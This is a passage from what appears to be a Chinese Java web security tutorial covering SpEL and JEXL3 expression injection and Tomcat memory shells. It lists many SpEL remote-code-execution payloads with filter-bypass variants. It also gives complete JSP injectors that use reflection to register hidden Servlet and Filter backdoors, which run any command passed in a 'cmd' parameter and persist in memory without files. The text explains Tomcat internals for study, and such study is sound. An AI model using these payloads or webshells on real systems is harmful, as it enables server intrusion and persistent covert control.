import org.springframework.expression.spel.standard.SpelExpressionParser;

public class SpelTest {
    public static void main(String[] args) {
        String cmdStr = "T(java.lang.String)";
        ExpressionParser parser = new SpelExpressionParser();//创建解析器
        Expression exp = parser.parseExpression(cmdStr);//解析表达式
        System.out.println(exp.getValue());//输出对应的类
    }
}
```

![](./images/182.webp)

自然我们也可以想到把他解析成 `java.lang.Runtime`，这样就有RCE了。这里就无耻的抄袭大b哥的博客了: [SPEL表达式注入总结及回显技术](https://boogipop.com/2023/08/06/SPEL%E8%A1%A8%E8%BE%BE%E5%BC%8F%E6%B3%A8%E5%85%A5%E6%80%BB%E7%BB%93%E5%8F%8A%E5%9B%9E%E6%98%BE%E6%8A%80%E6%9C%AF/)，看完就等于我学会了。

```
// PoC原型

// Runtime
T(java.lang.Runtime).getRuntime().exec("calc")
T(Runtime).getRuntime().exec("calc")

// ProcessBuilder
new java.lang.ProcessBuilder({'calc'}).start()
new ProcessBuilder({'calc'}).start()

******************************************************************************
// Bypass技巧

// 反射调用
T(String).getClass().forName("java.lang.Runtime").getRuntime().exec("calc")

// 同上，需要有上下文环境
#this.getClass().forName("java.lang.Runtime").getRuntime().exec("calc")

// 反射调用+字符串拼接，绕过如javacon题目中的正则过滤
T(String).getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("ex"+"ec",T(String[])).invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("getRu"+"ntime").invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime")),new String[]{"cmd","/C","calc"})

// 同上，需要有上下文环境
#this.getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("ex"+"ec",T(String[])).invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("getRu"+"ntime").invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime")),new String[]{"cmd","/C","calc"})

// 当执行的系统命令被过滤或者被URL编码掉时，可以通过String类动态生成字符，Part1
// byte数组内容的生成后面有脚本
new java.lang.ProcessBuilder(new java.lang.String(new byte[]{99,97,108,99})).start()

// 当执行的系统命令被过滤或者被URL编码掉时，可以通过String类动态生成字符，Part2
// byte数组内容的生成后面有脚本
T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(99).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(108)).concat(T(java.lang.Character).toString(99)))

// JavaScript引擎通用PoC
T(javax.script.ScriptEngineManager).newInstance().getEngineByName("nashorn").eval("s=[3];s[0]='cmd';s[1]='/C';s[2]='calc';java.la"+"ng.Run"+"time.getRu"+"ntime().ex"+"ec(s);")

T(org.springframework.util.StreamUtils).copy(T(javax.script.ScriptEngineManager).newInstance().getEngineByName("JavaScript").eval("xxx"),)

// JavaScript引擎+反射调用
T(org.springframework.util.StreamUtils).copy(T(javax.script.ScriptEngineManager).newInstance().getEngineByName("JavaScript").eval(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("ex"+"ec",T(String[])).invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime").getMethod("getRu"+"ntime").invoke(T(String).getClass().forName("java.l"+"ang.Ru"+"ntime")),new String[]{"cmd","/C","calc"})),)

// JavaScript引擎+URL编码
// 其中URL编码内容为：
// 不加最后的getInputStream()也行，因为弹计算器不需要回显
T(org.springframework.util.StreamUtils).copy(T(javax.script.ScriptEngineManager).newInstance().getEngineByName("JavaScript").eval(T(java.net.URLDecoder).decode("%6a%61%76%61%2e%6c%61%6e%67%2e%52%75%6e%74%69%6d%65%2e%67%65%74%52%75%6e%74%69%6d%65%28%29%2e%65%78%65%63%28%22%63%61%6c%63%22%29%2e%67%65%74%49%6e%70%75%74%53%74%72%65%61%6d%28%29")),)

// 黑名单过滤".getClass("，可利用数组的方式绕过，还未测试成功
''['class'].forName('java.lang.Runtime').getDeclaredMethods()[15].invoke(''['class'].forName('java.lang.Runtime').getDeclaredMethods()[7].invoke(null),'calc')

// JDK9新增的shell，还未测试
T(SomeWhitelistedClassNotPartOfJDK).ClassLoader.loadClass("jdk.jshell.JShell",true).Methods[6].invoke(null,{}).eval('whatever java code in one statement').toString()
```

## JEXL3表达式

JEXL（Java Expression Language）是 Apache Commons 提供的一个 Java 表达式语言库，JEXL3 是它的第三代实现，提供了类似 Java 语法的表达式解析和执行功能，常用于规则引擎、模板渲染、脚本执行等场景。JEXL 表达式是一种 **简化版的 Java 语法表达式**，它运行在 Java 虚拟机上，可以访问变量、调用方法、运算等，使用步骤一般是：

- 由 JEXL 引擎解析并执行表达式。
- 创建上下文（Context）并设置变量；
- 编写表达式；

先加一下依赖：

```
<dependency>
    <groupId>org.apache.commons</groupId>
    <artifactId>commons-jexl3</artifactId>
    <version>3.0</version>
</dependency>
```

详细的文章推荐这一篇：[Nexus Repository Manager3 JEXL3表达式注入浅析](https://xz.aliyun.com/news/7694)，写个简单的小demo看看：

```
package com.itheima.controller;

import org.apache.commons.jexl3.*;

public class JexlDemo {
    public static void main(String[] args) {
        // 创建 JEXL 引擎
        JexlEngine jexl = new JexlBuilder().create();

        // 定义表达式
        String expr = "user.name + ' 的年龄是 ' + user.age";

        // 创建表达式对象
        JexlExpression jexlExpr = jexl.createExpression(expr);

        // 设置上下文变量
        JexlContext context = new MapContext();
        context.set("user", new User("塔菲", 18));

        // 执行表达式
        Object result = jexlExpr.evaluate(context);
        System.out.println(result); // 输出：塔菲 的年龄是 18
    }

    public static class User {
        public String name;
        public int age;

        public User(String name, int age) {
            this.name = name;
            this.age = age;
        }
    }
}
```

![](./images/183.webp)

可以想见，既然他是简化版的Java语法表达式，自然也是可以直接执行命令的：

```
package com.itheima.controller;

import org.apache.commons.jexl3.*;

public class JexlTest {
    public static void main(String[] args) {
        String Exp = "233.class.forName('java.lang.Runtime').getRuntime().exec('calc')";

        JexlEngine engine = new JexlBuilder().create();
        JexlExpression Expression = engine.createExpression(Exp);

        JexlContext Context = new MapContext();

        Object rs = Expression.evaluate(Context);
        System.out.println(rs);
    }
}
```

![](./images/184.webp)

# 内存马

Java 内存马（Memory Shell） 是一种高级持久化攻击技术，它不依赖于磁盘文件，而是通过代码动态注入、类加载器、反射、字节码操作等方式，将恶意代码直接“挂载”到运行中的 Java 应用程序内存中，从而实现持久控制和命令执行。

简单来说，内存马是在不落地写文件的情况下，把后门隐藏在内存中，通常挂在 Web 容器（如 Tomcat、Spring、Jetty）内部的特定执行链路上，核心原理有下面几个：

- **Java 动态性**：Java 允许运行时加载类（如 `defineClass`），甚至修改现有类的行为。
- **类加载器（ClassLoader）机制**：攻击者可将恶意类加载进 JVM，加入已有的类加载链。
- **反射与 Unsafe**：可以突破访问控制，修改不可访问字段、注册组件。
- **Web 容器执行链劫持**：通过修改 `Filter`、`Servlet`、`Listener` 等组件行为，实现控制流劫持。
- **恶意组件注入**：注入恶意的 `Filter` / `Servlet` 等，成为“马”。

常见的内存马有这四种，目前也就先学这四种了：

| 类型 | 简介 | 挂载方式 |
| --- | --- | --- |
| `Filter型` 内存马 | 注册恶意 Filter 拦截请求 | `FilterRegistrationBean` 动态注册或反射 |
| `Servlet型` 内存马 | 注册恶意 Servlet 处理路径 | 反射修改 ServletContext |
| `Listener型` 内存马 | 注册监听器执行恶意代码 | 添加监听器对象 |
| `Agent型` 内存马 | 使用 `Instrumentation` 动态修改类字节码 | Java Agent attach 自注入 |
| `Valve型` 内存马 | 注册自定义 `Valve`，实现对请求的底层拦截和处理 | 通过反射获取 StandardContext 或 Engine，调用pipeline.addValve() 动态注册 |

## Servlet型内存马

Servlet 是 Java EE（现 Jakarta EE）中的一个用于处理请求并生成响应的服务端组件，本质上是运行在 Web 服务器（如 Tomcat）中的 Java 类，专门用于响应 HTTP 请求，通常用来构建动态网页。简单来说，Servlet 是一种用于扩展服务器功能、专门处理 Web 请求（如 HTTP）的 Java 程序，运行在 Servlet 容器中。

这里我们写一个ServletDemo.java（上一章的时候想必大伙已经学会了如何用tomcat搭建一个简单的web服务）：

```
import javax.servlet.*;
import javax.servlet.annotation.WebServlet;
import java.io.IOException;

// 通过注解配置路由路径，访问 http://localhost:8080/你的项目名/bkfish 会触发这个 Servlet
@WebServlet("/bkfish")
public class ServletDemo implements Servlet {

    /**
     * Servlet 被创建时调用，只执行一次。
     * 通常用于初始化资源（如数据库连接、文件、缓存等）。
     */
    @Override
    public void init(ServletConfig config) throws ServletException {
        System.out.println("init - Servlet 初始化");
    }

    /**
     * 每次有请求访问这个 Servlet 时，都会调用 service() 方法。
     * 所有的业务逻辑、请求处理、响应输出都应写在这里。
     */
    @Override
    public void service(ServletRequest request, ServletResponse response)
            throws ServletException, IOException {
        System.out.println("service - 处理请求");

        // 设置响应内容类型（否则浏览器可能乱码）
        response.setContentType("text/html;charset=UTF-8");

        // 获取输出流，写回浏览器
        response.getWriter().write("<h1>你好，塔菲！Servlet 运行成功！</h1>");
    }

    /**
     * 当 Servlet 被销毁时调用（如项目重启、服务器关闭）。
     * 通常用于资源释放（如关闭数据库连接、线程池等）。
     */
    @Override
    public void destroy() {
        System.out.println("destroy - Servlet 销毁");
    }

    /**
     * 获取 Servlet 的配置信息（较少使用，一般用不到）。
     */
    @Override
    public ServletConfig getServletConfig() {
        return null;
    }

    /**
     * 获取 Servlet 的描述信息（可用于文档/日志，一般用不到）。
     */
    @Override
    public String getServletInfo() {
        return "这是一个简单的 Servlet 示例";
    }
}
```

![](./images/185.webp)

Servlet的生命周期如下：

| 生命周期阶段 | 对应方法 | 触发时机 |
| --- | --- | --- |
| 初始化 | `init()` | 第一次请求 Servlet 时由容器自动调用，只执行一次 |
| 请求处理 | `service()` | 每次请求都会执行一次（可处理所有请求类型） |
| 销毁 | `destroy()` | 应用关闭、重启或容器卸载 Servlet 时调用，只执行一次 |

当我们访问bkfish这个接口的时候，日志如下：

![](./images/186.webp)

当我们关闭tomcat，就会显示摧毁：

![](./images/187.webp)

这样我们就简单的走了一遍 Servlet 的工作流程，大致明白它是怎么个事儿。

那么现在如果我们想执行恶意代码，自然而然就会想到在service方法里写入代码，比如写一个马：

```
package com.itheima.controller;

import javax.servlet.*;
import javax.servlet.annotation.WebServlet;
import java.io.IOException;

// 通过注解配置路由路径，访问 http://localhost:8080/你的项目名/bkfish  会触发这个 Servlet
@WebServlet("/bkfish")
public class ServletDemo implements Servlet {

    /**
     * Servlet 被创建时调用，只执行一次。
     * 通常用于初始化资源（如数据库连接、文件、缓存等）。
     */
    @Override
    public void init(ServletConfig config) throws ServletException {
        System.out.println("init - Servlet 初始化");
    }

    /**
     * 每次有请求访问这个 Servlet 时，都会调用 service() 方法。
     * 所有的业务逻辑、请求处理、响应输出都应写在这里。
     */
    @Override
    public void service(ServletRequest request, ServletResponse response)
            throws ServletException, IOException {
        System.out.println("service - 处理请求");

        String cmd = request.getParameter("cmd");
        if (cmd!= null) {
            Process process = Runtime.getRuntime().exec(cmd);
            java.io.BufferedReader bufferedReader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(process.getInputStream()));
            StringBuilder stringBuilder = new StringBuilder();
            String line;
            while ((line = bufferedReader.readLine()) != null) {
                stringBuilder.append(line + '\n');
            }
            response.getOutputStream().write(stringBuilder.toString().getBytes());
            response.getOutputStream().flush();
            response.getOutputStream().close();
            return;
        }
    }

    /**
     * 当 Servlet 被销毁时调用（如项目重启、服务器关闭）。
     * 通常用于资源释放（如关闭数据库连接、线程池等）。
     */
    @Override
    public void destroy() {
        System.out.println("destroy - Servlet 销毁");
    }

    /**
     * 获取 Servlet 的配置信息（较少使用，一般用不到）。
     */
    @Override
    public ServletConfig getServletConfig() {
        return null;
    }

    /**
     * 获取 Servlet 的描述信息（可用于文档/日志，一般用不到）。
     */
    @Override
    public String getServletInfo() {
        return "这是一个简单的 Servlet 示例";
    }
}
```

![](./images/188.webp)

加一个依赖：

```
<!-- https://mvnrepository.com/artifact/org.apache.tomcat/tomcat-catalina -->
<dependency>
    <groupId>org.apache.tomcat</groupId>
    <artifactId>tomcat-catalina</artifactId>
    <version>9.0.85</version>
    <scope>provided</scope>
</dependency>
```

参考<https://www.viewofthai.link/2022/07/20/servlet%e5%9e%8b%e5%86%85%e5%ad%98%e9%a9%ac/>，把它变成一个SevletShell.jsp，而这其实是注入了一个内存马：

```
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import = "org.apache.catalina.core.ApplicationContext"%>
<%@ page import = "org.apache.catalina.core.StandardContext"%>
<%@ page import = "javax.servlet.*"%>
<%@ page import = "java.io.IOException"%>
<%@ page import = "java.lang.reflect.Field"%>

<%
    class ServletDemo implements Servlet{
        @Override
        public void init(ServletConfig config) throws ServletException {}
        @Override
        public String getServletInfo() {return null;}
        @Override
        public void destroy() {}    public ServletConfig getServletConfig() {return null;}

        @Override
        public void service(ServletRequest servletRequest, ServletResponse servletResponse) throws ServletException, IOException {
            String cmd = servletRequest.getParameter("cmd");
            if (cmd != null) {
                Process process = Runtime.getRuntime().exec(cmd);
                java.io.BufferedReader bufferedReader = new java.io.BufferedReader(
                        new java.io.InputStreamReader(process.getInputStream()));
                StringBuilder stringBuilder = new StringBuilder();
                String line;
                while ((line = bufferedReader.readLine()) != null) {
                    stringBuilder.append(line + '\n');
                }
                servletResponse.getOutputStream().write(stringBuilder.toString().getBytes());
                servletResponse.getOutputStream().flush();
                servletResponse.getOutputStream().close();
                return;
            }
        }
    }
%>

<%
    ServletContext servletContext =  request.getSession().getServletContext();
    Field appctx = servletContext.getClass().getDeclaredField("context");
    appctx.setAccessible(true);
    ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);
    Field stdctx = applicationContext.getClass().getDeclaredField("context");
    stdctx.setAccessible(true);
    StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);
    ServletDemo demo = new ServletDemo();
    org.apache.catalina.Wrapper demoWrapper = standardContext.createWrapper();

//设置Servlet名等
    demoWrapper.setName("xyz");
    demoWrapper.setLoadOnStartup(1);
    demoWrapper.setServlet(demo);
    demoWrapper.setServletClass(demo.getClass().getName());
    standardContext.addChild(demoWrapper);

//设置ServletMap
    standardContext.addServletMappingDecoded("/xyz", "xyz");
    out.println("inject servlet success!");
%>
```

接着我们访问一次这个页面，应该能看到页面上显示`inject servlet success!`，接着访问xyz接口，我们就可以执行命令了：

![](./images/189.webp)

而在整个过程里我们没有写入文件，而是通过反射注入，绕过普通 Web 容器配置约束，一旦注入成功，只要 JVM 不重启，这个后门就一直生效。

[参考Tomcat-Servlet型内存马](https://longlone.top/%E5%AE%89%E5%85%A8/java/java%E5%AE%89%E5%85%A8/%E5%86%85%E5%AD%98%E9%A9%AC/Tomcat-Servlet%E5%9E%8B/)，这里补充一点知识，Tomcat是应用（java）服务器，它只是一个servlet容器，是Apache的扩展，但它是独立运行的，Tomcat由四大容器组成，分别是Engine、Host、Context、Wrapper。这四个组件是负责关系，存在包含关系。只包含一个引擎（Engine）：

- **Engine（引擎）**：表示可运行的Catalina的servlet引擎实例，并且包含了servlet容器的核心功能。在一个服务中只能有一个引擎。同时，作为一个真正的容器，Engine元素之下可以包含一个或多个虚拟主机。它主要功能是将传入请求委托给适当的虚拟主机处理。如果根据名称没有找到可处理的虚拟主机，那么将根据默认的Host来判断该由哪个虚拟主机处理。
- **Host （虚拟主机）**：作用就是运行多个应用，它负责安装和展开这些应用，并且标识这个应用以便能够区分它们。它的子容器通常是 Context。一个虚拟主机下都可以部署一个或者多个Web App，每个Web App对应于一个Context，当Host获得一个请求时，将把该请求匹配到某个Context上，然后把该请求交给该Context来处理。主机组件类似于Apache中的虚拟主机，但在Tomcat中只支持基于FQDN(完全合格的主机名)的“虚拟主机”。Host主要用来解析web.xml
- **Context（上下文）**：代表 Servlet 的 Context，它具备了 Servlet 运行的基本环境，它表示Web应用程序本身。Context 最重要的功能就是管理它里面的 Servlet 实例，一个Context代表一个Web应用，一个Web应用由一个或者多个Servlet实例组成。
- **Wrapper（包装器）**：代表一个 Servlet，它负责管理一个 Servlet，包括的 Servlet 的装载、初始化、执行以及资源回收。Wrapper 是最底层的容器，它没有子容器了，所以调用它的 addChild 将会报错。

![](./images/190.webp)

其中webapps文件夹即是我们的Host，webapps中的文件夹(如examples/ROOT)代表一个Context，每个Context内包含Wrapper，Wrapper 则负责管理容器内的 Servlet。

虽然StandardContext中提供了动态注册Servlet的方法，但是并未实现，所以需要我们自己去实现一个添加Servlet的功能。在Wrapper的初始化中，可以看到它首先是创建了一个Wrapper，然后通过set方法配置了一些属性，其中这个load-on-startup顾名思义就是配置启动优先级的：

![](./images/191.webp)

接着继续配置wrapper的servletClass:

![](./images/192.webp)

配置完成之后会将wrapper放入StandardContext的child里:

![](./images/193.webp)

接着会遍历web.xml中servlet-mapping的servlet-name和对应的url-pattern，调用`StandardContext.addServletMappingDecoded()`添加servlet对应的映射:

![](./images/194.webp)

所以Servlet的初始化如下：

- 通过 context.createWapper() 创建 Wapper 对象
- 设置 Servlet 的 LoadOnStartUp 的值
- 设置 Servlet 的 Name
- 设置 Servlet 对应的 Class
- 将 Servlet 添加到 context 的 children 中
- 将 url 路径和 servlet 类做映射

接下来我们分析Servlet的装载流程，可以看到，是在加载完Listener和Filter之后，才装载Servlet:

![](./images/195.webp)

上面这里通过 `findChildren()`方法从StandardContext中拿到所有的child并传到`loadOnStartUp()`方法处理，而`loadOnStartUp`这个方法的作用是将所有load-on-startup属性大于0的wrapper加载，这也是为什么我们的内存马代码里必须有一句`demoWrapper.setLoadOnStartup(1)`：

![](./images/196.webp)

事实上 load-on-startup 就是用来指定 Servlet 容器在启动 Web 应用时是否立即加载某个 Servlet，如果没有指定，那么只有在该servlet被调用时才加载，所以说我们的内存马必须要有这个属性。

现在我们知道了，手动注册一个servlet的流程如下：

- 找到StandardContext
- 继承并编写一个恶意servlet
- 通过 context.createWapper() 创建 Wapper 对象
- 设置 Servlet 的 LoadOnStartUp 的值
- 设置 Servlet 的 Name
- 设置 Servlet 对应的 Class
- 将 Servlet 添加到 context 的 children 中
- 将 url 路径和 servlet 类做映射

现在我们来分析一下这个内存马，第一部分的代码比较简单，就是定义了一个内联 `Servlet` 类 `ServletDemo`，和我们最开始的demo差不多，主要是第二部分，首先看到这里，我们使用反射获取了 Tomcat 内部结构：

```
<%
ServletContext servletContext = request.getSession().getServletContext();

// 反射获取 org.apache.catalina.core.ApplicationContext
Field appctx = servletContext.getClass().getDeclaredField("context");
appctx.setAccessible(true);
ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);

// 反射获取 org.apache.catalina.core.StandardContext
Field stdctx = applicationContext.getClass().getDeclaredField("context");
stdctx.setAccessible(true);
StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);
%>
```

`ServletContext` 是标准 Servlet API 提供的接口，正常程序不能操作底层，但我们通过两层反射，成功获取 Tomcat 的 `StandardContext` 实例，这个对象包含整个 Web 应用的 Servlet 管理器，有了 `StandardContext`，就可以动态注入新的 Servlet（即挂马）。

接着再往下看，我们动态注册了一个 Servlet：

```
ServletDemo demo = new ServletDemo();
org.apache.catalina.Wrapper demoWrapper = standardContext.createWrapper();

// 设置 Servlet 配置
demoWrapper.setName("xyz");
demoWrapper.setLoadOnStartup(1);
demoWrapper.setServlet(demo);
demoWrapper.setServletClass(demo.getClass().getName());
standardContext.addChild(demoWrapper);

// 添加路由映射
standardContext.addServletMappingDecoded("/xyz", "xyz");
out.println("inject servlet success!");
%>
```

我们首先创建一个 `Wrapper`（Tomcat 中封装 Servlet 的对象），设置 Servlet 名字、类名、优先加载等参数，然后通过 `addChild` 添加到容器的子组件，最后通过 `addServletMapping` 映射访问路径 `/xyz` 到这个挂载的 Servlet，所以我们最后就可以通过访问<http://localhost:8080/springmvc_01_quickstart_war/xyz?cmd=calc.exe>执行命令。

## Filter型内存马

Java 中的 **Filter（过滤器）** 是 Java EE 提供的一种组件，用于在请求到达 Servlet 之前或响应返回客户端之前对请求或响应做统一处理。常见用途包括：

- 权限验证
- 请求日志记录
- 编码设置
- 敏感词过滤
- 防止 XSS、SQL 注入
- 请求拦截实现登录校验等

简单来说，Filter 会拦截 HTTP 请求，并在执行目标 Servlet 之前或之后执行代码，是否放行取决于 `chain.doFilter()` 方法，我们只需要实现 `javax.servlet.Filter` 接口，重写其中的 `doFilter` 方法通过注解 `@WebFilter` 或 `web.xml` 配置过滤路径，最后在容器里运行即可。

比如我们创建一个MyFilter.java，作用是拦截所有请求然后在命令行进行输出：

```
package com.itheima.controller;

import javax.servlet.*;
import javax.servlet.annotation.WebFilter;
import java.io.IOException;

// 拦截所有请求（包括 .jsp, .html 等）
@WebFilter("/*")
public class MyFilter implements Filter {

    @Override
    public void init(FilterConfig filterConfig) throws ServletException {
        System.out.println("Filter 初始化");
    }

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
            throws IOException, ServletException {

        System.out.println("请求进入 Filter 之前处理");

        // 放行请求
        chain.doFilter(request, response);

        System.out.println("响应返回客户端之前处理");
    }

    @Override
    public void destroy() {
        System.out.println("Filter 被销毁");
    }
}
```

现在我们再访问任何一个页面，就可以看到控制台的输出，这就说明这次请求其实被我们拦截进行操作了：

![](./images/197.webp)

多个 Filter 的执行可以通过 `@WebFilter` 的 `@Order`（Spring Boot）或在 `web.xml` 中配置顺序。而filter如果不执行 `chain.doFilter()`，请求不会继续到目标 Servlet，也就是说请求就中断了。

我们来了解一下在Tomcat中与Filter密切相关的几个类:

- FilterDefs：存放FilterDef的数组 ，FilterDef 中存储着我们过滤器名，过滤器实例，作用 url 等基本信息
- FilterConfigs：存放filterConfig的数组，在 FilterConfig 中主要存放 FilterDef 和 Filter对象等信息
- FilterMaps：存放FilterMap的数组，在 FilterMap 中主要存放了 FilterName 和 对应的URLPattern
- FilterChain：过滤器链，该对象上的 doFilter 方法能依次调用链上的 Filter
- WebXml：存放 web.xml 中内容的类
- ContextConfig：Web应用的上下文配置类
- StandardContext：Context接口的标准实现类，一个 Context 代表一个 Web 应用，其下可以包含多个 Wrapper
- StandardWrapperValve：一个 Wrapper 的标准实现类，一个 Wrapper 代表一个Servlet

这里我们来跟一下Filter的工作流程，可以发现它是根据filterChain来去做filter的

![](./images/198.webp)

我们找到filterChain的定义：

![](./images/199.webp)

跳转到这个createFilterChain，可以发现它会先调用 `getParent()` 方法获取 `StandardContext`，再获取filterMaps，而这个filterMaps顾名思义，就是在 filterMap 存放过滤器的名字以及作用的 url:：

![](./images/200.webp)

接下来遍历 filterMaps 中的 filterMap，如果发现符合当前请求 url 与 filterMap 中的 urlPattern 匹配且通过filterName能找到对应的filterConfig，则会将其加入filterChain:

![](./images/201.webp)

至此filterChain组装完毕，重新回到 StandardContextValue 中，后面会调用 `filterChain.doFilter()` 方法:

![](./images/202.webp)

filterChain.doFilter()会在内部调用internalDoFilter()：

![](./images/203.webp)

会从filters中依次拿到filter和filterConfig，最终调用`filter.doFilter()`:

![](./images/204.webp)

流程如下：

![](./images/205.webp)

根据上面的调试，我们发现最关键的就是`StandardContext.findFilterMaps()`和`StandardContext.findFilterConfig()`，而这两个方法都是直接从StandardContext中取到对应的属性，那么我们只要往这2个属性里面插入对应的filterMap和filterConfig即可实现动态添加filter的目的：

![](./images/206.webp)

![](./images/207.webp)

事实上StandardContext直接提供了对应的添加方法，比如这个addFilterMapBefore，而且看名字就知道，它应该向可以容器的过滤器映射表中添加一个 FilterMap，并插入到已有映射的前面。

![](./images/208.webp)

只不过它前面有一个校验，我们跟一下这个validateFilterMap，可以发现它会根据filterName去寻找对应的filterDef，没有的话就直接抛出异常了，这里得注意一下：

![](./images/209.webp)

我们找找添加filterDefs的方法，可以看到这里直接有现成的，所以添加一下就行了：

![](./images/210.webp)

但是filterConfigs就没有现成的方法可以add了，得用反射手动获取然后添加。

最后总结下Filter型内存马(即动态创建filter)的步骤:

- 获取StandardContext
- 继承并编写一个恶意filter
- 实例化一个FilterDef类，包装filter并存放到StandardContext.filterDefs中
- 实例化一个FilterMap类，将我们的 Filter 和 urlpattern 相对应，存放到StandardContext.filterMaps中(一般会放在首位)
- 通过反射获取filterConfigs，实例化一个FilterConfig(ApplicationFilterConfig)类，传入StandardContext与filterDefs，存放到filterConfig中

按照这个逻辑，我们不难写出代码SevletShell.jsp：

```
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="java.util.Map" %>
<%@ page import="java.io.IOException" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterDef" %>
<%@ page import="org.apache.tomcat.util.descriptor.web.FilterMap" %>
<%@ page import="java.lang.reflect.Constructor" %>
<%@ page import="org.apache.catalina.core.ApplicationFilterConfig" %>
<%@ page import="org.apache.catalina.Context" %>
<%@ page language="java" contentType="text/html; charset=UTF-8" pageEncoding="UTF-8"%>

<%
    class FilterDemo implements Filter {
        @Override
        public void init(FilterConfig filterConfig) throws ServletException {}
        @Override
        public void destroy() {}
        @Override
        public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
                throws IOException, ServletException {
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                Process process = Runtime.getRuntime().exec(cmd);
                java.io.BufferedReader bufferedReader = new java.io.BufferedReader(
                        new java.io.InputStreamReader(process.getInputStream()));
                StringBuilder stringBuilder = new StringBuilder();
                String line;
                while ((line = bufferedReader.readLine()) != null) {
                    stringBuilder.append(line + '\n');
                }
                response.getOutputStream().write(stringBuilder.toString().getBytes());
                response.getOutputStream().flush();
                response.getOutputStream().close();
                return;
            }
        }
    }
%>

<%
        // 获取StandardContext
        ServletContext servletContext =  request.getSession().getServletContext();
        Field appctx = servletContext.getClass().getDeclaredField("context");
        appctx.setAccessible(true);
        ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);
        Field stdctx = applicationContext.getClass().getDeclaredField("context");
        stdctx.setAccessible(true);
        StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);

        // 获取filterConfigs
        Field Configs = standardContext.getClass().getDeclaredField("filterConfigs");
        Configs.setAccessible(true);
        Map filterConfigs = (Map) Configs.get(standardContext);

        Filter filter = new FilterDemo();

        String name = "fushuling";
        // FilterDef
        FilterDef filterDef = new FilterDef();
        filterDef.setFilter(filter);
        filterDef.setFilterName(name);
        filterDef.setFilterClass(filter.getClass().getName());
        standardContext.addFilterDef(filterDef);

        // FilterMap
        FilterMap filterMap = new FilterMap();
        filterMap.addURLPattern("/*");
        filterMap.setFilterName(name);
        filterMap.setDispatcher(DispatcherType.REQUEST.name());
        standardContext.addFilterMapBefore(filterMap);

        //ApplicationFilterConfig
        Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class, FilterDef.class);
        constructor.setAccessible(true);
        ApplicationFilterConfig filterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext, filterDef);
        filterConfigs.put(name, filterConfig);

        out.print("Inject Success !");
%>
```

先访问SevletShell.jsp注入内存马，接着访问任何一个页面，我们都可以直接使用cmd进行代码注入，灵活性相比servlet的马大的多：

![](./images/211.webp)

这里解释一下我们的马，首先 FilterDemo 就不用介绍了，就是一个恶意类，然后这里我们是和之前一样获取StandardContext：

```
ServletContext servletContext = request.getSession().getServletContext();
Field appctx = servletContext.getClass().getDeclaredField("context");
ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);
Field stdctx = applicationContext.getClass().getDeclaredField("context");
StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);
```

接着构造并注册了一个 `FilterDef`：

```
FilterDef filterDef = new FilterDef();
filterDef.setFilter(filter);
filterDef.setFilterName(name);
filterDef.setFilterClass(filter.getClass().getName());
standardContext.addFilterDef(filterDef);
```

然后构造并注册 `FilterMap`（拦截路径），这个 `FilterMap` 指定了路径匹配规则，这里是拦截所有请求，`addFilterMapBefore()` 是关键操作，表示将这个 Filter 插入到 Filter 链的最前面，防止被其他过滤器拦截或跳过：

```
FilterMap filterMap = new FilterMap();
filterMap.addURLPattern("/*");  // 所有路径
filterMap.setFilterName(name);
filterMap.setDispatcher("REQUEST");
standardContext.addFilterMapBefore(filterMap);
```

最后的最后，通过反射注册 `ApplicationFilterConfig` 让 Tomcat 真正使用该 Filter：

```
Constructor constructor = ApplicationFilterConfig.class.getDeclaredConstructor(Context.class, FilterDef.class);
constructor.setAccessible(true);
ApplicationFilterConfig filterConfig = (ApplicationFilterConfig) constructor.newInstance(standardContext, filterDef);
filterConfigs.put(name, filterConfig);
```

## Listener型内存马

在 Java 中，**Listener（监听器）** 是一种用于事件驱动编程的设计模式，常用于 GUI、Web 或其他需要响应某些事件（如点击、输入、改变等）的场景。它的核心思想是：**一个对象监听另一个对象的事件，一旦事件发生，监听器就会被回调执行。**

| 术语 | 说明 |
| --- | --- |
| 事件源（Event Source） | 产生事件的对象 |
| 事件对象（Event Object） | 封装事件相关信息（如时间、来源等） |
| 监听器（Listener） | 一个接口，定义了处理事件的方法 |
| 注册监听器 | 事件源需要提供方法，允许监听器注册 |

这里我们来写个小demo：

```
package com.itheima.controller;

interface MyListener {
    void onClick(); // 监听器接口，定义一个回调方法
}

class Button {
    private MyListener listener; // 用于存储监听器

    // 设置监听器
    public void setListener(MyListener listener) {
        this.listener = listener;
    }

    // 模拟点击事件
    public void click() {
        System.out.println("按钮被点击了！");
        if (listener != null) {
            listener.onClick(); // 调用监听器的回调方法
        }
    }
}

public class ListenerTest {
    public static void main(String[] args) {
        Button button = new Button();

        // 注册监听器（使用 lambda 表达式）
        button.setListener(() -> {
            System.out.println("监听器：我知道按钮被点了！");
        });

        // 模拟点击按钮
        button.click();
    }
}
```

![](./images/212.webp)

这里我们的监听器就是一个接口，可以通过 `setListener()` 注册，而在调用 `click()` 时触发监听器的 `onClick()` 方法。

